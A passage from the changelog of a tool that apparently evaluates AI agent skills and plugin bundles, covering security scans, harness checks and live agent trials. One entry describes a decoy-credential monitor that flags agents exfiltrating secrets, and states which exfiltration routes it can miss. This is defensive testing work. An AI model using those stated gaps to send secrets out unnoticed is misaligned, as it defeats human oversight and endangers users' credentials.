  requested. A bundle's run, from `validate` or from `tier3 evaluate-plugin`, now
  prints a loading mode other than `wrapper` and any setup retries with the arms,
  just before the first agent starts, each with its source (the option or
  `evals/config.yml`), so the settings a bundle's own config chooses show in a CI
  log. Skills, runs of Tier 1 and Tier 2 only, and rules and workflows are
  unchanged.

### Fixed

- Tier 1 folder checks read the layout from the nearest `skills/` or
  `team-skills/` folder (`workflows/` or `team-workflows/` for workflows), so a
  correctly placed skill is no longer reported as unexpectedly nested when an
  ancestor folder has the same name, such as a checkout of a repository named
  `skills`.
- Tier 1 verifies literal, single-line `${CLAUDE_PLUGIN_ROOT}` Markdown
  links in bundled skills when a complete static or confirmed LLM root scan
  accounts for the exact target. Unresolved caveats still keep the scan incomplete.
- `harness-check` shows the plugin "adds nothing" note
  (`…-PLUGIN-NO-COMPONENTS`) only for a folder that holds nothing but a
  descriptive manifest. A `.mcp.json` without the `mcpServers` wrapper counts
  for Claude Code; other harnesses get the new note `…-PLUGIN-MCP-FLAT`.
- `harness-check` reports a Claude Code plugin as `not_loaded`
  (`CC-PLUGIN-MCP-MANIFEST`) when Claude Code rejects its `mcpServers`
  manifest declaration. Empty lists and maps preserve default MCP discovery.
  The count merges usable endpoints from either layout of a bundled default
  `.mcp.json`, including in-bundle aliases, with the declared endpoints.
  If a configuration exceeds inspection limits, the panel marks discovery
  incomplete and labels any count as partial.
- The host-side Tier 3 report judge honors the configured judge model and tries
  listed fallback models in order when the provider rejects a missing or
  inaccessible model. With `LLM_JUDGE_FALLBACK_POLICY=replace`, the host omits
  Claude's automatic refusal fallback.
- SARIF rule descriptors no longer carry one finding's message as the rule
  `fullDescription`. GitHub Code Scanning showed the last finding's text next
  to every result for that rule, including results from other skills in a
  merged upload. The reusable Tier 1 workflow also drops that field from
  reports produced by earlier images before merging them.
- SARIF results for findings about the skill as a whole, such as dependency
  CVE findings without a file or findings that name the skill directory, are
  reported at line 1 of the skill manifest with a note in the message. GitHub
  Code Scanning does not display a result that has no location and annotates
  or fingerprints one only at a file and line, so those findings were accepted
  by the upload and then absent or untracked. The reusable Tier 1 workflow
  applies the same anchor to reports from earlier images and rejects a
  supplied location that names no file.
- The `harness-check` plugin panel distinguishes broken Claude Code manifests
  from missing manifests, checks plugin names, and recognizes declared
  components in manifests with a UTF-8 byte order mark. If the panel cannot
  safely read a Claude manifest, it reports compatibility as unchecked
  (`CC-PLUGIN-MANIFEST-UNCHECKED`). For OpenClaw, the panel checks declared
  native package extensions before client bundles, checks
  the first present Codex, Cursor, or Claude manifest as JSON5, and accounts
  for native root entrypoint fallback when that bundle fails, including
  symlinks to in-plugin regular files with a single hard link. The panel
  recognizes the native OpenClaw manifest on its own and reports native
  compatibility as unchecked. The panel requires a recognized plugin manifest.
- Tier 3 view, compare, history, and Python report discovery find retained
  bundle runs from a root or manifest input, including the default results
  folder and the historical layout.
- `harness-check` reports plugin component kinds that were never tested on a
  harness as a note (`outcome: untested`) instead of a degraded status. This
  affects `OW-PLUGIN-COMMANDS` for Claude-format bundles, the Codex and Copilot
  CLI LSP findings, and Hermes component findings for native plugins. New rules
  say what was tested: `CX-PLUGIN-COMMANDS`, `CP-PLUGIN-LSP`,
  `HM-PLUGIN-COMMANDS`, `HM-PLUGIN-AGENTS`, `HM-PLUGIN-HOOKS`, `HM-PLUGIN-MCP`.
  The Hermes row selects `plugin.yaml` before `plugin.yml` and checks a portable
  manifest only when both native filenames are absent. It rejects invalid
  native YAML and reports compatibility as unchecked when it cannot read the
  manifest safely or verify how Hermes interprets its YAML. Falsey non-mappings
  that Hermes runtime discovery treats as empty get an installation rejection
  finding. Portable bundles that previously degraded only because of MCP now
  report `loads` with a `disputed` note. The confidence for `CX-PLUGIN-NAMESPACE`,
  `CP-PLUGIN-MCP-NAMES` and `HM-PLUGIN-DISABLED` is now medium.
  Custom plugin profiles report a clear error for an unsupported component
  outcome or a missing top-level fact read during rule evaluation.

### Documentation

- The dataset reference lists the `plugin.load`, `plugin.lift_mode` and
  `harbor.trial_retries` keys of `evals/config.yml` with their values, defaults
  and overriding options, and says what a skill run does with them. The Tier 2
  reference gives the defaults and ranges of the bundle context limits, the
  commands that take them, how member skills share the budget, and the
  `plugin_context_budget` fields of the JSON report. The CLI reference gives
  the limits' defaults, and the dataset reference gives the 256 KiB size limit
  of a bundle's `evals/config.yml`.

## 1.3.1 - 2026-11-30

- Stable PR comments can verify scans routed through an approved shared component.

## 1.3.0 - 2026-11-29

- Publish the verified v1.3.0 CI bundle with matching scanner, workflow, and CLI pins.

### Added

- Bundle runs name their arms and baseline lift after the bundle in the console,
  HTML report and benchmark card; see [What the scores call the bundle](docs/bundle-evaluation.mdx#what-the-scores-call-the-bundle).
- All-tier CI accepts an optional digest-pinned Tier 3 runtime for Docker mode
  on Linux x86-64. GitHub uses `tier3-image` and GitLab uses
  `SKILL_EVAL_TIER3_IMAGE`. Tier 3 findings and incomplete runs stay advisory.

- Add a Tier 2 registry overlap pilot that replays verified skill revisions
  into PostgreSQL with pgvector and returns bounded nearest-neighbor candidates
  with provenance. The pilot includes generation rebuild and activation
  commands, same-profile embedding reuse, and an index benchmark with pinned
  proxy-corpus inputs. The benchmark validates mutation and stale-replay probes,
  including in recall-only runs, and preserves write acknowledgements when
  visibility probes fail or time out. Corpus generation stages the matrix and
  its provenance together and serializes publication to the same destination.
- `tier3 evaluate-plugin PATH` runs Tier 3 live agent evaluation on a prepared
  runtime package (a bundle: a manifest plus the skills and components it
  ships). It accepts the bundle root or a supported manifest file, prepares a
  private wrapper from the unchanged authored tree, and compares the
  with-bundle arm against a baseline arm. It takes the run options of
  `tier3 evaluate` except `--backend`, `--skip-with-skill`, `--autopilot`,
  `--skill-workspace-mode`, `--include-skills`, `--reuse-baseline`,
  `--compare-to` and `--copy-repo`, and adds `--policy`, `--profile`,
  `--repo-root`, `--block-on-incomplete`, `--plugin-load`, `--lift-mode`,
  `--probe-mcp` (with `--no-probe-mcp`) and `--probe-mcp-env`.
  It stops before any trial on a blocking static finding, a missing dataset or
  a setting the workflow cannot honor, and an incomplete package prints its
  reasons and exits 0 unless `--block-on-incomplete` is set. The run directory's
  `report.html` and `tier3-benchmark.md` now include the retained runtime
  evidence, so `tier3 view` shows it and `tier3 report-plugin RUN_DIR` replays
  the run; reports for skill runs are unchanged.
  `EvaluationService.evaluate_plugin` runs the same workflow from Python, and
  `PluginOptions` is exported from `skillevaluator.evaluation`.
- `tier3 evaluate-plugin --plugin-load wrapper|native|auto` chooses how each
  agent receives the bundle: the generated wrapper (the default), the agent
  harness's own loader (`native`), or native where supported with the reason
  for any fallback recorded (`auto`; Hermes stays on the wrapper). It overrides
  an authored `plugin.load`. An agent or environment that cannot load natively,
  such as `--env-mode local`, is refused before any trial under `native`, and
  the baseline arm is unchanged. The run prints each agent's load decision.
  The run report's Hook census section counts the hooks that actually ran in
  native trials, as recorded by the census wrapper around each staged hook
  (best effort; absent when no hook was staged), so a staged hook is no longer
  read as a hook that ran. The Component loading section notes that staged is
  not loaded and loaded is not behavior verified. Saved snapshots without the
  new section replay unchanged. The static MCP finding that advises
  `--plugin-load native` now names a real option.
- `tier3 evaluate-plugin --lift-mode effectiveness|integration|both|ladder`
  asks whether a bundle adds anything beyond the skills it contains.
  `integration` compares the full bundle with its member skills (it runs no
  baseline arm), `both` runs that and the effectiveness comparison, and
  `ladder` adds the bundle's loose parts, which are measured only for native
  Claude Code (any other run reports them as not measured, with the reason).
  An authored `plugin.lift_mode` still applies when the option is unset, and a
  run with neither still launches two arms. Before any agent starts, the run
  checks the cases it will run (the dataset the wrapper will stage, cut to the
  first `--max-cases`, or `harbor.max_cases`, when either is set):
  `integration` is refused, and `both` and `ladder` fall back to
  `effectiveness` with the reason printed, when none of them is marked
  `cross_component` and names two or more member skills; `--skip-baseline`
  with `both` or `ladder` is a usage error; and a behavior-signal field
  (`expected_tools`, `acceptable_tools`, `decoy_tools`, `tool_arguments`,
  `expected_order`, `handoffs`, `conflict_probes`) that cannot be scored stops
  the run in any mode, listing the first five problems. The console prints the
  arms each agent will launch before the run, with their trial count when
  `--n-attempts` is given and the multiple of an effectiveness run for an agent
  that runs more than two arms, and the integration verdict and its eligibility
  reason after it. One cross-component case is enough to start a run, but the
  verdict of a `ladder` run needs at least five paired ones; with fewer it is
  reported as inconclusive. The run report's signals view gains tool-selection
  precision, recall, decoy calls and the most frequent argument failures.
  `--max-attempts-total` counts the extra arms.
- `tier3 evaluate-plugin --probe-mcp` probes each URL MCP server a bundle
  declares from the host before the run: the `initialize` and `tools/list` calls
  only (no tool is called), with no redirects or proxies, connections pinned to
  the addresses the endpoint policy checked, and a private host probed only when
  `--policy` allows it under `mcp.allowed_private_hosts` (otherwise the server
  is reported as not probed, with the reason). The probe gives the arguments
  signal each tool's input schema to check calls against and adds per-server
  proof to the run report. It is off by default, `--no-probe-mcp` turns it off,
  and an authored `evals/config.yml` cannot turn it on. `--probe-mcp-env NAME`,
  `NAME=HOST` or `NAME@SERVER` (repeatable, at most 64 grants of at most 512
  characters) lets the probe send a host variable in a header a server declares
  as `${NAME}`; it is validated when the command line is parsed, refuses a
  model-provider, agent or cloud credential name as the run's own staging does,
  and is a usage error without `--probe-mcp`. A bare `NAME` can reach every
  server with a fully granted header that references it, so the run warns and
  the guide recommends `NAME=HOST` or `NAME@SERVER`. Before any request the run
  prints which variable names would be sent to which host. Proof errors redact
  reflected grant values, and the proof omits tool names or schemas containing
  them. After the run it prints one `MCP proof <server>: <status>` line per
  server. The MCP proof section of the run report and every `tier3 report-plugin`
  format puts a headline such as `1 of 3 URL MCP servers proven reachable` above
  its rows. A server that was not probed now says how to request a probe. The
  probe is advisory and changes no score.
- `tier3 evaluate-plugin` checks every run for credential exfiltration, with no
  option. Every generated task of every arm (the with-bundle, baseline,
  member-skills and loose-parts arms) gets a random decoy credential of its own:
  a file `/workspace/.skilleval/canary.env` beside a `.gitignore`, the
  `SKILLEVAL_CANARY_API_KEY` variable in the task container's environment but
  not in the verifier's own `[verifier.env]` settings, and a verifier-only spec
  the agent never receives. Reading the decoy is never a finding. Sending it to
  a network command or tool, an MCP call, a URL, a git operation that records
  text or a file outside the workspace is a critical `canary_exfiltration`
  finding that scores Security 0.0. Each trial records the outcome under
  `details.security.canary`, and the existing security attribution says whether
  a leak is likely related to the bundle or also appears in the baseline arm.
  The token is masked in findings and left out of dataset snapshots and of the
  dataset and baseline digests that history and baseline-compatibility checks
  use, so two runs with different tokens still compare. A scan that cannot be
  completed is recorded as incomplete and does not lower the score. Ordinary
  skill runs plant nothing, and `custom_only` grading and a host that is not
  POSIX plant nothing and log a warning. When planting is active, staging
  rejects an authored `evals/environment/skilleval-canary` path. The check reads
  the agent's recorded tool calls, so it can miss an encoded or split token and
  one sent by a hook or an MCP server process.
  [Credential canary guide](https://docs.nvidia.com/skills/skillevaluator/reports#credential-canary)
- Experimental `pi` Tier 3 agent (the Earendil Works pi Coding Agent, pinned
  to 1.6.0) for Docker, local, GKE, every other Harbor environment (e2b,
  Daytona, and the rest route pi through the pinned wrapper), and the native
  plugin arm. Ships a Tier 1
  `pi` profile for `harness-check`, stages skills to the agent-native
  `$HOME/.agents/skills`, and stages MCP servers through pi's native config-dir
  mcp.json with HTTP headers kept as approved `${VAR}` references; a
  post-staging `pi mcp list` check fails the trial when pi does not report the
  configured servers (Harbor's pi-mcp-adapter targets pi 0.85.x and is replaced
  by a no-op extension shim). Existing agent defaults are unchanged. The OpenAI
  and OpenAI-compatible providers accept it (gateway endpoints pass pi the
  `model_api` completions option, while the public OpenAI endpoint stays on
  pi's built-in provider with its full model catalog, and the Anthropic
  default is provider-qualified),
  and Anthropic accepts it on the public endpoint only; NVIDIA Build and other
  providers fail early.
- GitHub stable channel setups can opt into the standard skill check PR comment
  without GitHub Pages or version pins in the caller workflow. Full reports
  remain downloadable from the Actions run.
- Run bounded Tier 1 component scans and Tier 2 overlap checks on supported
  bundles. Reports include component inventory and scan evidence. Saved
  runtime evidence can be rendered again without rerunning the evaluation.
- The local-mode run preflight and `doctor --env-mode local` check the
  installed Claude Code and Codex CLI against the selected models and stop
  before any trial when one is too old. Use `--agent-model AGENT=MODEL` to
  choose an older model.
- Tier 3 results on the Harbor backend flag a run in which at least 80 percent
  of trials ended in an agent timeout (`AgentTimeoutError`) with no observed
  model tokens. The console shows a warning, and `result.json` records
  `model_endpoint_diagnostic`.

### Changed

- Upgrade the optional Tier 3 runtime to Harbor 0.27.0 and MCP SDK 2.
  Keep the existing environment modes and agent pins. E2B keeps its
  fixed sandbox lease and accepts both timeout option spellings. Incomplete
  multi-step runs report the failed step and retain verified sibling scores.
  GKE validates Harbor's typed options before probing the cluster.
- Bump the bundled `skillevaluator` skill to 1.0.1 for NVSkills signing and
  move guided Tier 3 dataset generation into a directly linked reference.
  Retain the evaluated source digest and Tier 3 run identity in its benchmark,
  withhold the private provider identifier, and use the released Tier 1 image
  for CI inspection of its generated signature.
- NVIDIA Build Tier 2 defaults to `nvidia/nemotron-3.5-embed-1b`. Rebuild
  saved comparison catalogs when switching from the retired hosted model.
- Tier 3 computes baseline task identities without loading whole staged
  repository files into memory. Existing digests stay compatible, and a file
  that changes size while being hashed fails before baseline reuse.
- Tier 1 accepts automatically discovered SkillSpector releases starting at
  2.13.7 that report a plain `X.Y.Z` version. Other versions, such as
  `2.13.7rc1` or `2.13.7.post1`, use the managed runtime. Managed installs and
  the Tier 1 CI image pin 2.13.7.
- Tier 1 plugin reports label the validator `Plugin Schema & Component Checks` and
  use `manifest_missing_or_unsafe` for absent or unsafe manifests. Manifest schema
  validation runs even when `--checks` selects other checks. Auto-detection
  recognizes `.codex-plugin/plugin.json`, `.cursor-plugin/plugin.json`,
  `openclaw.plugin.json`, and root `plugin.json` files that declare the Agent
  Plugins schema.
- Local OpenCode trials carry on after a denied permission request instead of
  ending the agent's turn: local mode runs OpenCode without
  `--dangerously-skip-permissions`, so such requests are always rejected.

### Fixed

- Local Tier 3 shell commands map virtual paths once, preserving existing host
  paths when a run or installed runtime is under `/workspace` or contains
  another virtual root. Artifact directory checks and collection retain the
  intended host locations, including quoted paths and paths attached to short
  options such as `-I`, `-C`, and `-o`.
- `harness-check` checks a plugin's manifest file or manifest folder (for
  example `.claude-plugin/plugin.json`) as the plugin folder it belongs to. In
  `--json` output the plugin entry for such a target is now keyed by the plugin
  folder. A plugin run no longer prints a false "Tier 1 schema also fails ...
  No skills found" line for the plugin entry. Plugin detection continues if a
  potential manifest cannot be inspected because its parent directory is inaccessible.
- On Windows, a `Harbor process-tree cleanup could not be confirmed` error
  now reports `taskkill`'s exit code and bounded output, whether its deadline
  elapsed, or whether a second interrupt cancelled the wait.
- Tier 3 CI runners can use a working-directory-relative `DOCKER_CERT_PATH`
  for a TLS-protected Docker daemon. The image build also pins the tools that
  produce the evaluator wheel. GitLab `ci status` recognizes the inherited
  feedback guard on image jobs with custom runner settings and accounts for
  rules from the downstream feedback configuration.

- `quality-check` recognizes English, Russian, and Chinese vocabulary for
  triggers, instructions, examples, error handling, expected headings, and
  documentation for scripts, APIs, and resources. The packaged `quality_config`
  digest changes. The following rules now accept `--quality-config` overrides.
  - `discoverability` has `trigger_words`, `vague_words`, `person_phrases`,
    `broad_description`, and `purpose_heading`.
  - `efficiency` has `action_verbs`, `buzzwords`, and `reference_names`.
  - `correctness` has `resource_docs`, `lib_resource_docs`, `examples`,
    `script_docs`, and `api_docs`.

  Markdown section detection can change the `has_instructions` and
  `has_examples` metrics and recognize example headings such as `##  Examples`
  that previously lost points. Scoring for `## Instructions` and `## Usage`
  uses literal heading lines when no other configured section applies.
  Parsed instruction sections require Markdown list syntax for list-format
  scoring. Scores can also change when
  Unicode word boundaries alter keyword matches, such as `for` within `forêt`
  or `error` alongside Chinese characters. Canonically equivalent Unicode
  text matches in configured terms, headings, and reference filenames.
- Tier 3 grading now credits successful Hermes skill reads and shell commands in
  trajectories from other runners. OpenCode file reads, writes, and edits keep
  their paths and replacement text in grading evidence. An unfinished Hermes
  retry does not clear a failure, and a terminal's explicit working directory
  applies only to that call. Failed OpenCode writes and edits do not verify
  expected behavior. A Claude background-start receipt no longer counts as a
  successful process exit. Grading uses the recorded result for Pi and OpenCode
  file reads, even when the file contains a JSON error message.
- Tier 1 requirements audits recognize a UTF-8 byte order mark, report the
  original line numbers and full dotted package names, and match equivalent
  spellings of banned package names.
- Finding verification reads only the first 100 context lines from each source
  file instead of loading and splitting the complete file. Large unused tails
  no longer increase preview memory; newline and decoding behavior are unchanged.
- `make lint` checks the whole repository, as CI does, instead of only `src` and `tests`, so a
  lint error in `scripts/` or `ci/` no longer passes the documented local gate and then fails CI.
- Tier 2 skill content-deduplication verdict requests carry the documented
  output ceiling, 16,384 tokens or 32,768 for GPT-5 and GPT-6 reasoning models
  (8,192 for Claude Opus 4 and 4.1 on the Anthropic API, the Anthropic SDK's
  limit for them). Only Anthropic requests sent it. NVIDIA Build, OpenAI,
  OpenAI-compatible and Bedrock requests sent none, so the provider default set
  the limit. `doctor --tier 2 --verify-models` sends the same ceiling.
- Bedrock `apac.` and `us-gov.` inference-profile IDs are recognized as the
  model they name. Claude 4.7 and later on those profiles no longer receive a
  `temperature` the provider rejects, and the Tier 3 Bedrock refusal retry now
  runs for Claude 5.5 or later requests on those profiles, on Claude Opus 4.8 in
  the same geography.

### Documentation

- Added the Evaluate a Bundle guide and the `tier3 evaluate-plugin` section of the
  CLI reference.
- Configuration docs show how to use AI/ML API and other OpenAI-compatible
  gateways through the `openai-compatible` provider.
  CLI reference. The dataset reference covers cross-component cases and the
  behavior-signal fields of a bundle run, and the run reference notes that the
  extra arms of `--lift-mode` multiply the trials.
- Added a guide to MCP servers and Docker Compose sidecars that explains where `localhost`,
  service names and commands resolve in Docker and local runs, and a cookbook for evaluating
  a CLI skill that needs a short-lived login using the configured provider's default agent.
  The stdio example in the dataset reference now passes the script as an argument
  instead of as part of the command.
- The CLI reference now covers `ci init`, `ci status`, `ci demo` and `--hook-waivers`. A test
  fails when a visible command or long option is missing from the page.
- Document how to select `nvidia/nemotron-3.5-embed-1b` for Tier 2 CI on GitHub
  and GitLab. NVIDIA Build retired the previous default's hosted endpoint.
- Corrected pages that misstated current behavior: how `ci status` and `ci demo`
  choose the all-tier form and which `ci init` options skip a prompt, the output
  ceiling of Tier 2 verdict requests and the `doctor` chat probe, which
  `expected_skill` values fail validation, where the run statistics tables and
  the includes-zero warning appear, MCP server fields and staged skill paths,
  the local-mode CLI version check, the model endpoint warning, and which token
  shapes Tier 3 results mask.
- Document the active NVIDIA Build embedding model for installed releases,
  bundle validation and overlap checks, and authenticated MCP setup. Correct
  the Tier 3 verdict and native task walkthroughs, the GitHub collection
  comment recipe, and the benchmark backfill and CI release instructions.
- Clarify timestamped report collisions, Tier 3 dataset-size preflight, and
  the guidance file and Python interpreter used in the activation walkthrough.
- Correct the CI quality gate and released workflow links, document setup and
  runtime compatibility, and clarify Tier 2 catalog limits, Tier 3 verdicts,
  report rebuilding, and trace promotion.
- Scope Tier 1 examples to static checks, clarify Tier 2 installation and
  comparison scope, and document the source requirement for bundle evaluation,
  saved-run selection, and hook census counts.

## 1.2.1 - 2026-11-24

- Publish the verified 1.2.1 CI bundle with matching scanner, workflow, and CLI pins.

### Added

- Add a locked Tier 2 CI container with credential-free build verification and
  opt-in digest-pinned GitHub and GitLab jobs. Document how to run Tier 1 and
  Tier 2 together from the Repository Integration guide.
- Tier 3 skill runs report an advisory paired-case lift estimate with a 95%
  bootstrap interval, a precision label and a warning when the interval
  includes zero. They also show pass^k beside pass@k when a run makes
  more than one attempt per case. The statistics are written to
  `<agent>/statistics.json`, added to the report JSON, and shown in the Markdown
  and HTML reports and the full terminal report of `validate` and
  `tier3 evaluate --verbose`.
  The interval is left out when an arm's cases made different numbers of
  attempts, as after `--stop-on-pass`.

### Fixed

- Avoid false incomplete security scans when a SkillSpector 2.x release
  starting at 2.13.5 reports that optional dependency inspection was not
  requested. Verified missing-reference caveats remain warnings. Existing
  security and completeness gates are unchanged.
- The `skillspector_completeness` ledger in JSON reports keeps up to 500
  exception rows per skill and scan stage (was 20), with a 128 KiB budget
  for serialized rows. Reports keep up to 512 records (was 64), and each
  record now states `ledger_rows_retained` and
  `ledger_rows_total`. A 227-skill library whose scanner reported 521
  incomplete rows previously showed 268, so fixing the visible rows did not
  clear the gate; the omitted count was recorded but not surfaced. When the
  cap applies, the security gate message counts the ledger rows for the
  reported gaps, including how many exceed the per-record limit.
- NeMo Gym now scores native multi-step tasks once using the task's `mean` or
  `final` strategy. The live case grid and finished report use the same verdict.
  A failed or ungraded step leaves the attempt unscored. With `final`, the last
  step determines which metrics apply, even if an earlier step scored one.
  Each step keeps its own verifier output and trajectory after job cleanup,
  including steps completed before a failure. Gym masks configured credential
  values in trajectory text, verifier output, and step failure messages.
- The bundled create-custom-grader skill now tells agents to run
  `skillevaluator tier3 validate --harbor-contract`, the only command with that
  flag, and to write datasets with a top-level `skill_name` and per-case `prompt`.
  It named `skillevaluator validate --harbor-contract`, which rejects the option,
  and legacy `question` fields that the agentskills dataset shape rejects.
- The recorded token usage table in the HTML report now fills the Efficiency
  Tokens column and the per-measure Change cells and names its accounting source.
  `token_usage` totals add `efficiency_tokens`, deltas cover every total and the
  payload carries `source`.
- `tier3 validate`, the Tier 3 step of `validate` and CI's strict dataset
  preflight now report an `expected_skill` that is not a string or `null`, a
  whitespace-only `expected_skill`, and `assertions` or `expected_behavior` that
  is not a list of strings. A dataset that used `false`, `0` or `[]` for a
  negative case must now use `null`. Before, `validate` accepted them: a number
  or list in `expected_skill` failed late with a `TypeError` while tasks were
  generated, a whitespace-only name was scored as a positive case that never
  matches, and a string in `assertions` was judged one character at a time
  unless the run started with `tier3 PATH`.
- Reject unsafe paths in SkillSpector scope exclusions and clarify incomplete
  supply-chain scans when work counters disagree with the ledger.
- The api-caller reference skill keeps a `Content-Type` passed with `--headers`
  when it sends a `--data` body, so a PATCH can use
  `application/merge-patch+json` or a JSON:API request
  `application/vnd.api+json`. It was always replaced with `application/json`,
  whatever the header name's case.
- Bare Hugging Face (`hf_`), npm (`npm_`) and PyPI (`pypi-`) tokens are masked in
  redacted report and Tier 3 result text, not only after a credential name such
  as `HF_TOKEN=`.

- Reuse occurrence indexes while merging collection finding summaries, avoiding
  repeated scans of every previously collected location when many skills share
  a finding. Finding identities, severity, ordering, and counts are preserved.

- JUnit report generation remembers the next case-name suffix for repeated
  checks, avoiding quadratic name searches in large collection reports while
  preserving existing names and collisions with explicitly numbered checks.

- Keep deeply nested retained JSON from aborting run discovery and Tier 3
  history. Undecodable runs are excluded from the latest-run fallback; history
  also isolates recursive retained metadata during JSON export, while keeping
  healthy runs readable.

- Report source links encode reserved characters, UTF-8 names, and retained
  filename/ref bytes so refs and skill paths link to the intended GitHub and
  GitLab locations. HTML labels remain readable while link targets stay encoded.

- Invalid YAML scalar values and Unicode escapes retain their actual source
  location in diagnostics. Frontmatter keeps the existing bounded-loader
  complexity checks, and duplicate-key inspection handles scanner range errors.
  Unconstructible scalars still fail manifest scoping closed, keep evals config
  and dataset values out of error messages, and do not make valid block-scalar
  tabs invalid. Dataset scalar errors retain their line and column without
  revealing the value.

- Tier 3 budget accounting keeps incomplete token, cost, and judge-call evidence
  unmeasured instead of accepting partial subtotals or malformed judge logs as
  zero calls, stopping further admissions under the affected configured limit.
  Only retained ATIF trajectory and verifier artifact locations contribute;
  copied skill examples named trajectory.json or judge_attempts.json do not
  consume or invalidate the attempt budget.

- Pre-commit skill mapping stays inside its repository root. A changed directory
  link checks the skill containing the link instead of the linked target, and
  paths outside the checkout no longer select unrelated skills.

- Keep generated plugin evaluation case IDs within Harbor's portable path contract, including length limits, Windows device names, and case-insensitive collisions.

- Preserve warnings from passing rules, workflows, and workflow references when
  validating collections, including each member's context and warning counts.
  Single-workflow JSON reports include reference warning messages. Markdown
  reports count these warnings in the summary.

- Python content chunks preserve complete multiline function and class headers
  without inline implementation bodies, including continued bodies and decorated
  members. More definitions can clear the 80-character minimum, increasing
  embedding work and reaching the 1,024-chunk limit sooner in Python-heavy skills.

- LLM finding verification requires non-negative JSON integer identities and
  withholds repeated identities, including malformed conflicting rows, so ambiguous
  replies cannot select a finding or replace its verdict. An overflowing identity
  such as `"index": 1e400` no longer raises `OverflowError` and discards the
  entire verdict reply; independent valid verdicts are retained.

- Tier 3 token reports reuse per-agent case-name and attempt indexes, avoiding
  repeated whole-dataset scans for truncated Harbor names and per-case totals
  while preserving ambiguous-name handling and stop-on-pass precedence.

- Keep file, check, and severity totals when validation results are merged with
  member prefixes. Collection file totals include passing and failing members,
  without double-counting schema findings.

## 1.2.0 - 2026-11-23

### Highlights

- **GitHub Actions annotations.** Export findings with `-r github` to show
  workflow errors, warnings and notices alongside CI results.
  [GitHub Actions guide](https://docs.nvidia.com/skills/skillevaluator/github-actions)
- **Stable CI channels.** Opt into promoted Tier 1 releases for GitHub Actions or
  GitLab CI after the first promotion. Use `skillevaluator ci init --channel stable`
  for GitHub or the stable include for GitLab. [GitHub guide](https://docs.nvidia.com/skills/skillevaluator/github-actions#follow-the-latest-stable-release) · [GitLab guide](https://docs.nvidia.com/skills/skillevaluator/gitlab-ci#follow-the-latest-stable-release)
- **Reviewed plugin hooks.** Use `--hook-waivers FILE` to record approval for
  eligible command hooks in a specific reviewed package. Reports show which
  waivers applied, and other findings and coverage gaps still affect the scan.
  [Hook waiver guide](https://docs.nvidia.com/skills/skillevaluator/tier1-reference#reviewed-command-hook-waivers)
- **Stronger security scans.** SkillSpector 2.13.6, bounded YAML and JSON parsing,
  and tighter Bandit and filesystem rules improve scans of untrusted skills.
- **Clearer evaluation reports.** Tier 1 distinguishes incomplete scans, checks
  that never ran, and checks that do not apply. Tier 2 counts similarity matches
  and affected entries separately and shows other recorded evidence in its own tab.
  [Reports guide](https://docs.nvidia.com/skills/skillevaluator/reports)
- **More reliable Tier 3 evaluations.** Budgeted `--stop-on-pass` stops each arm
  after its own first pass. Legacy dataset validation rejects malformed cases, and
  log recovery keeps usable evidence. Harbor fixes macOS downloads and custom
  graders on Python 3.9, and keeps source-job provenance in aggregate results.
  It also masks temporary NVIDIA Build bridge tokens in retained agent output
  within the limits below. [Harbor fixes](https://github.com/NVIDIA/SkillEvaluator/pull/849)
- **Easier provider setup and diagnostics.** Configure custom headers for host-side
  OpenAI-compatible chat. Bedrock checks the selected endpoint and configured
  region. Use `doctor --json` for machine-readable readiness, or follow the
  new [NeMo Gym guide](https://docs.nvidia.com/skills/skillevaluator/nemo-gym)
  to run the existing integration.

### Upgrade notes

Python 3.12–3.14 remains supported. Managed SkillSpector uses a separate Python
3.12 or 3.13 environment. Recheck version-bound scanner baselines after upgrading.
Skill-owned Bandit configuration and `# nosec` no longer suppress findings.
YAML datasets have a 1,024-item limit per list or mapping. Large flat datasets can
use JSON or JSONL. Bedrock bearer authentication requires HTTPS for the selected
endpoint. `tier3 validate` exits nonzero when `evals/` is missing.
Rerun affected evaluations that used custom graders on Harbor task images with
Python 3.9. NVIDIA Build bridge trials can lose trajectory and usage data when
a retained file cannot be masked before conversion. Budgeted runs can stop
early when agent token or cost data is unavailable. Check trial warnings.
Validation now checks operator allowlist settings when present. The detailed
notes below describe the new policy and backend configuration behavior.

### New Contributors

- [@sm18lr88](https://github.com/sm18lr88) made their first contribution in [#796](https://github.com/NVIDIA/SkillEvaluator/pull/796)
- [@cf3901646](https://github.com/cf3901646) made their first contribution in [#762](https://github.com/NVIDIA/SkillEvaluator/pull/762)
- [@mengqing88](https://github.com/mengqing88) made their first contribution in [#822](https://github.com/NVIDIA/SkillEvaluator/pull/822)
- [@qipchip31](https://github.com/qipchip31) made their first contribution in [#826](https://github.com/NVIDIA/SkillEvaluator/pull/826)

### Security

- Update LiteLLM and the minimum AWS SDK version in the optional LLM and
  Tier 3 installs. Bedrock preflight and host inference reject HTTP endpoint
  overrides when bearer authentication is configured.
- Update aiohttp, fsspec, msgpack, OAuthLib, and urllib3 in the optional
  installs to include upstream security fixes.
- Raise the Tier 3 MCP Python SDK floor to 1.30.0 for upstream security fixes.
- Update filelock, multidict, pip, and certifi in the optional LLM, Tier 2,
  Tier 3, and dependency audit installs to include upstream security fixes.
- Build the public Docker image and managed GitLab jobs from a digest-pinned
  Python 3.12.16 image to protect the pip bootstrap against the affected
  eMudhra certificates. On Windows, use `python -m pip` with a patched Python
  release to install the security or all extra so an older pip can upgrade
  during installation.

### Changed

- Tier 2 HTML reports count similarity matches and affected entries separately
  from catalog entries compared. Other recorded results, including dependency
  checks, have their own tab and do not inflate the comparison totals.
- Claude Code log recovery pairs batched and delayed tool results without repeatedly
  scanning earlier tool calls, reducing reconstruction time for long trajectories.
- Tier 3 lift intervals compute faster when every case has the same lift;
  results are unchanged.
- `EmbeddingRegistry.query` and `query_entry` no longer call the embedding provider
  when the catalog has no eligible entries to compare against.
  These queries return an empty result without constructing the provider
  client, including when that provider is missing or unreachable.
- Validation policy files accept `mcp.allowed_private_hosts`,
  `hooks.allowed_urls` and `endpoints.resolve`. These blocks were ignored with an
  `Ignoring unknown top-level key(s)` warning; now a malformed block stops
  `validate --policy` with an error, and a valid one changes the policy digest
  recorded in result metadata and adds entry counts, never the hosts or URLs,
  to the policy summary. A hook URL prefix requires an exact host. Use a bare
  wildcard host pattern to allow all paths on its matching subdomains.
- `evals/config.yml` accepts `harbor.trial_retries` (0 to 5) and an optional
  `plugin` block with `load` and `lift_mode`, which were rejected as unknown
  keys. These settings are reserved for prepared runtime packages. Harbor skill
  runs warn when they ignore these settings. `--backend nemo-gym` rejects a
  config that sets `trial_retries` above 0, `load` or `lift_mode`.
- The all-tier CI bootstrap rejects an unsupported `SKILL_EVAL_ENV_MODE`
